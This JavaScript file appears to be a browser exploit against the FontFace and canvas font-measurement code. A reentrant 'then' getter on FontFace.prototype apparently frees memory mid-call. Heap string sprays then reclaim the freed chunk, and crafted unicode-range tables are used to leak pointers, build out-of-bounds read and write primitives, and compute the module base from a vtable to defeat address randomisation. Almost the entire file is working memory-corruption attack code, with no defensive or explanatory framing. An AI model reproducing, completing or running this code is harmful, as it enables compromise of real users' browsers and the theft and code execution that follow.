//#region Constants
const state = { leak: null, oob: null };

let savedThenDescriptor = null;
let writeFamilyCounter = 0;
//#endregion
//#region State
function dropStringRefs() {
  if (state.leak) state.leak.str = null;
  state.oob = null;
}
//#endregion
//#region Trigger
function installThenGetter(handler) {
  savedThenDescriptor = Object.getOwnPropertyDescriptor(FontFace.prototype, 'then');
  let depth = 0;
  Object.defineProperty(FontFace.prototype, 'then', {
    configurable: true,
    get() {
      if (depth) return undefined;
      depth = 1;
      try {
        handler();
      } finally {
        depth = 0;
      }
      return undefined;
    },
  });
}

function restoreThenGetter() {
  Object.defineProperty(FontFace.prototype, 'then', savedThenDescriptor);
  savedThenDescriptor = null;
}

function addFamily(family, unicodeRange) {
  const desc = {};
  if (unicodeRange) desc.unicodeRange = unicodeRange;
  const face = new FontFace(family, 'local(Helvetica)', desc);
  face.loaded;
  document.fonts.add(face);
}

function measure(family, sizePx, text = 'a') {
  const ctx = new OffscreenCanvas(10, 10).getContext('2d');
  ctx.font = `${sizePx}px ${family}`;
  ctx.measureText(text);
}
//#endregion
//#region Table
function bytesToFlatString(bytes) {
  let s = '';
  for (let i = 0; i < bytes.length; i += 1) s += String.fromCharCode(bytes[i]);
  s.charCodeAt(bytes.length - 1);
  return s;
}

function buildTableBytes(spec) {
  const LAYOUT = activeLayout();
  const a = new Uint8Array(LAYOUT.stringLen);
  for (let i = 0; i < LAYOUT.bucketCount; i += 1) {
    const o = LAYOUT.valueCharOffset + LAYOUT.bucketStride * i;
    writeU64(a, o, spec.buffer);
    writeU32(a, o + 8, spec.cap);
    writeU32(a, o + 12, spec.size);
  }
  return a;
}

function bucketState(str, bucketIndex) {
  const LAYOUT = activeLayout();
  const o = LAYOUT.valueCharOffset + LAYOUT.bucketStride * bucketIndex;
  const b = [];
  for (let k = 0; k < 16; k += 1) b.push(str.charCodeAt(o + k) & 0xff);
  const inline = [];
  for (let k = 0; k < 16; k += 1) inline.push(str.charCodeAt(o + 16 + k) & 0xff);
  const buf = readU64(b, 0);
  const cap = readU32(b, 8);
  const size = readU32(b, 12);
  return {
    buffer: buf,
    cap,
    size,
    inlineFrom: readU32(inline, 0),
    inlineTo: readU32(inline, 4),
    inlinePtr: readU64(inline, 8),
  };
}

function detectLeak(str) {
  const LAYOUT = activeLayout();
  for (let i = 0; i < LAYOUT.bucketCount; i += 1) {
    const st = bucketState(str, i);
    const validTo = st.inlineTo === 0x7fffffff || st.inlineTo === LAYOUT.unicodeRangeMax;
    if (st.size === 1 && st.cap === 1 && st.buffer !== 0n && validTo) {
      const chunk = st.buffer - BigInt(LAYOUT.bucketSize) - BigInt(LAYOUT.bucketSize * i);
      return { chunk };
    }
  }
  return null;
}
//#endregion
//#region Leak
function runLeakRound(config) {
  const nKeys = config.keysInGetter;
  const sprayN = config.spray;
  const family = 'galberik_2_0_fake_font_leak';
  const bytes = buildTableBytes({ buffer: 0n, cap: 0, size: 0 });
  const spray = [];
  addFamily(family, null);
  let triggered = false;

  installThenGetter(() => {
    if (triggered) return;
    triggered = true;
    for (let k = 0; k < nKeys; k += 1) {
      try {
        measure(family + ', sans-serif', 30 + k);
      } catch {}
    }
    for (let k = 0; k < sprayN; k += 1) {
      try {
        spray.push(bytesToFlatString(bytes));
      } catch {}
    }
  });

  try {
    measure(family, 10);
  } finally {
    restoreThenGetter();
  }

  for (let i = 0; i < spray.length; i += 1) {
    const hit = detectLeak(spray[i]);
    if (hit) return { chunk: hit.chunk, str: spray[i] };
  }
  fail('Unable to reclaim leak chunk');
}

function runStageLeak(config) {
  const r = runLeakRound(config);
  config.chunk = r.chunk;
  state.leak = { chunk: r.chunk, str: r.str };
}
//#endregion
//#region Write
function runWriteRound(target, from, to, config) {
  const LAYOUT = activeLayout();
  const nKeys = config.keysInGetter;
  const sprayN = config.spray;
  if (!(from >= 0 && to >= from && to <= LAYOUT.unicodeRangeMax)) fail('Invalid unicode range', { from, to });
  const range = `U+${from.toString(16).toUpperCase()}-${to.toString(16).toUpperCase()}`;
  const family = `galberik_2_0_fake_font_write_${writeFamilyCounter += 1}`;
  const bytes = buildTableBytes({ buffer: BigInt(target), cap: 1, size: 0 });
  const spray = [];
  addFamily(family, range);
  let triggered = false;

  installThenGetter(() => {
    if (triggered) return;
    triggered = true;
    for (let k = 0; k < nKeys; k += 1) {
      try {
        measure(family + ', sans-serif', 30 + k);
      } catch {}
    }
    for (let k = 0; k < sprayN; k += 1) {
      try {
        spray.push(bytesToFlatString(bytes));
      } catch {}
    }
  });

  try {
    measure(family, 10);
  } finally {
    restoreThenGetter();
  }

  const targetBig = BigInt(target);
  for (let i = 0; i < spray.length; i += 1) {
    for (let b = 0; b < LAYOUT.bucketCount; b += 1) {
      const st = bucketState(spray[i], b);
      if (st.size === 1 && st.cap === 1 && st.buffer === targetBig) return;
    }
  }
  fail('Unable to reclaim write target');
}
//#endregion
//#region OOB
function stageOob(config) {
  const LAYOUT = activeLayout();
  if (!state.leak) fail('Leak chunk is not available');
  const str = state.leak.str;
  const chars = state.leak.chunk + BigInt(LAYOUT.dataDelta);
  runWriteRound(chars, 2, LAYOUT.unicodeRangeMax, config);
  let ptr = 0n;
  for (let i = 7; i >= 0; i -= 1) ptr = (ptr << 8n) | BigInt(str.charCodeAt(8 + i) & 0xff);
  if (ptr === 0n) fail('Unable to derive OOB base');
  runWriteRound(state.leak.chunk, 2, LAYOUT.unicodeRangeMax, config);
  state.oob = { str };
}

function oobByte(off) {
  if (!state.oob) fail('OOB state is not available');
  return state.oob.str.charCodeAt(off) & 0xff;
}

function oobU64(off) {
  let x = 0n;
  for (let i = 7; i >= 0; i -= 1) x = (x << 8n) | BigInt(oobByte(off + i));
  return x;
}

function leakModuleBase(config) {
  const OFFSETS = activeOffsets();
  if (!state.oob) fail('OOB state is not available');
  const v = oobU64(0);
  const vtable = BigInt(OFFSETS.vtable_css_font_accessor);
  if ((v & 0xfffn) !== (vtable & 0xfffn)) fail('Unexpected vtable shape: ' + toHex(v));
  const base = v - vtable;
  if ((base & 0xfffn) !== 0n) fail('Module base is not aligned: ' + toHex(base));
  config.moduleBase = base;
}
//#endregion
